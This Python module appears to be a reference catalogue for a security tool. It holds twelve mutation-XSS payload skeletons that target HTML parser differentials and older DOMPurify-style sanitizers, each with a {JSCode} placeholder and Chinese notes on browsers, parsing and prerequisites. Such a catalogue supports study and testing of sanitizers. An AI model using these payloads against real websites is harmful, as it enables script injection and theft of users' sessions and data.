"""Sanitized mutation-XSS (mXSS) parser-differential skeletons."""

from __future__ import annotations

from dataclasses import dataclass


@dataclass(frozen=True)
class MxssSkeleton:
    id: str
    name: str
    skeleton: str
    browser_support: str
    parser_notes: str
    prerequisites: tuple[str, ...]
    contexts: tuple[str, ...] = ()
    disabled: bool = False

    def context_warning(self, current_context: str) -> str:
        if not self.contexts or current_context in self.contexts:
            return ""
        return "⚠ 当前上下文可能不满足该骨架的解析前置条件（仍显示供对照）"

    def searchable_text(self) -> str:
        return " ".join(
            (
                self.id,
                self.name,
                self.skeleton,
                self.browser_support,
                self.parser_notes,
                " ".join(self.prerequisites),
                " ".join(self.contexts),
            )
        )


GLOBAL_NOTE = "实际可达性依赖具体解析器、清洗器与版本；以下骨架仅作脱敏结构对照，{JSCode} 由用户自行替换。"


def load_mxss_skeletons() -> list[MxssSkeleton]:
    return [
        MxssSkeleton(
            "form_math_mglyph",
            "form / math / mglyph / style 链",
            "<form><math><mtext></form><form><mglyph><style></math><img src onerror={JSCode}>",
            "Chrome/Edge（Blink）、Firefox（Gecko）历史版本；Safari/WebKit 需按版本验证",
            "form 嵌套与 MathML 整合点触发重新解析，style 作为原始文本改变后续标签的命名空间。",
            ("需 innerHTML/outerHTML/insertAdjacentHTML 等 HTML 解析 sink", "需经过旧版本 DOMPurify 或类似清洗器的序列化再解析", "需 CSP 允许事件处理器"),
            ("dom_sink", "html_text", "iframe_srcdoc"),
        ),
        MxssSkeleton(
            "noscript_breakout",
            "noscript 闭合差异",
            '<noscript><p title="</noscript><img src=x onerror={JSCode}>">',
            "Chrome/Edge、Firefox、Safari 的行为随脚本启用状态/清洗器版本不同",
            "脚本启用时 noscript 内容按原始文本处理；禁用或清洗器重新序列化时可能按标签解析。",
            ("需 innerHTML 赋值或清洗器二次解析", "需脚本启用/禁用路径差异", "需事件处理器未被清洗"),
            ("dom_sink", "html_text", "iframe_srcdoc"),
        ),
        MxssSkeleton(
            "style_breakout",
            "style 闭合差异",
            '<style><a title="</style><img src=x onerror={JSCode}>">',
            "Blink/Gecko/WebKit 的实际结果依清洗器序列化与解析器版本",
            "style 为原始文本元素；属性中的 </style> 在重新解析时可能提前结束样式并生成新标签。",
            ("需先把该结构作为 HTML 解析，再序列化并再次解析", "需清洗器保留 title 属性中的片段", "需 CSP 允许事件处理器"),
            ("dom_sink", "html_text"),
        ),
        MxssSkeleton(
            "math_mtext_table",
            "math / mtext / table / mglyph / style 链",
            '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror={JSCode}&gt;">',
            "主要在 Blink 旧版本/旧 DOMPurify 组合中作为教学样例；需逐版本验证",
            "MathML 整合点、table foster parenting 与注释/style 原始文本共同改变树构建路径。",
            ("需 innerHTML 赋值", "需旧版本 DOMPurify（或类似解析-序列化清洗器）", "需 CSP 允许事件处理器"),
            ("dom_sink", "iframe_srcdoc"),
        ),
        MxssSkeleton(
            "svg_p_style",
            "svg / p / style 链",
            '<svg></p><style><a id="</style><img src=1 onerror={JSCode}>">',
            "Blink/WebKit 历史 mXSS 样例；现代版本可能已修复或行为不同",
            "svg 外来内容、非法 p 结束标签与 style 原始文本的组合触发重新解析。",
            ("需 innerHTML 赋值", "需清洗器二次解析且保留属性", "需事件处理器未被清洗"),
            ("dom_sink", "html_text", "svg"),
        ),
        MxssSkeleton(
            "math_option_mglyph",
            "math / option / mglyph 长链",
            "<math><mtext><option><FAKEFAKE><option></option><mglyph><svg><mtext><style><a title=\"</style><img src='#' onerror='{JSCode}'>\">",
            "旧版 Blink/DOMPurify 教学样例；不同版本可达性差异很大",
            "MathML option/mglyph 整合点嵌套 svg/mtext/style，重新解析时属性引号上下文发生变化。",
            ("需 innerHTML/DOMPurify 旧版本组合", "需清洗器保留单引号属性", "需 CSP 允许事件处理器"),
            ("dom_sink", "iframe_srcdoc"),
        ),
        MxssSkeleton(
            "comment_tag",
            "注释内标签",
            "<!--<img src=x onerror={JSCode}>-->",
            "所有现代浏览器：注释内标签通常不执行；仅异常清洗/序列化路径可能触发",
            "普通 HTML 解析会把 <!-- 到 --> 当注释；mXSS 需要清洗器错误移除注释边界后再解析。",
            ("需去注释/序列化后再进入 HTML 解析", "单纯 innerHTML 赋值不足以触发", "需事件处理器未被清洗"),
            ("dom_sink", "html_text"),
        ),
        MxssSkeleton(
            "cdata_difference",
            "CDATA 解析差异",
            "<![CDATA[<img src=x onerror={JSCode}>]]>",
            "HTML 命名空间：bogus comment；SVG/XML 命名空间：CDATA 区段。现代浏览器依命名空间表现不同",
            "在 HTML 中 CDATA 标记不是真正的 CDATA；在 SVG/XML 中是。命名空间切换决定内部标签是否成为节点。",
            ("需 SVG/XML 命名空间或解析器切换", "需二次解析/序列化", "需事件处理器未被清洗"),
            ("svg", "xml", "dom_sink"),
        ),
        MxssSkeleton(
            "template_inert",
            "template 惰性内容",
            "<template><svg><script>{JSCode}</script></svg></template>",
            "所有现代浏览器：template 内容默认惰性；需后续移动到文档/重新解析",
            "template 内容是独立的惰性片段；直接插入 innerHTML 不会执行，但 clone/append 或序列化再解析可能改变结果。",
            ("需后续把 template 内容导入文档", "需清洗器允许 script/svg 内容", "需 CSP 允许脚本或事件处理器"),
            ("dom_sink", "html_text"),
        ),
        MxssSkeleton(
            "svg_math_switch",
            "SVG ↔ MathML 命名空间切换",
            "<math><mtext><svg><style><!--</style><img src=x onerror={JSCode}>",
            "Blink/Gecko/WebKit 的整合点实现随版本变化；仅解析差异对照",
            "MathML 整合点内嵌 SVG，再进入 style 原始文本；重新解析后事件属性可能进入 HTML 节点。",
            ("需 innerHTML 或等价 HTML 解析 sink", "需清洗器重新序列化", "需按目标解析器版本验证"),
            ("dom_sink", "html_text", "svg"),
        ),
        MxssSkeleton(
            "svg_foreignobject",
            "SVG foreignObject 内 HTML 解析",
            "<svg><foreignObject><img src=x onerror={JSCode}></foreignObject></svg>",
            "Chrome/Edge、Firefox、Safari 支持 foreignObject；事件属性是否保留取决于清洗器",
            "foreignObject 内重新进入 HTML 解析模式，img/事件属性按 HTML 规则处理。",
            ("需 innerHTML 等 HTML sink", "需清洗器允许 foreignObject", "需 CSP 允许事件处理器"),
            ("dom_sink", "html_text", "svg", "iframe_srcdoc"),
        ),
        MxssSkeleton(
            "table_foster_script",
            "table 内 SVG script",
            "<table><svg><script>{JSCode}</script></svg></table>",
            "所有现代浏览器：table foster parenting 与 SVG script 组合；innerHTML 下 script 通常不执行",
            "table 解析的 foster parenting 会移动节点；SVG script 是否执行取决于节点是否被解析为脚本以及插入方式。",
            ("需二次解析/移动到文档", "需清洗器允许 svg/script", "需 CSP 允许脚本"),
            ("dom_sink", "html_text", "iframe_srcdoc"),
        ),
    ]


__all__ = ["MxssSkeleton", "GLOBAL_NOTE", "load_mxss_skeletons"]
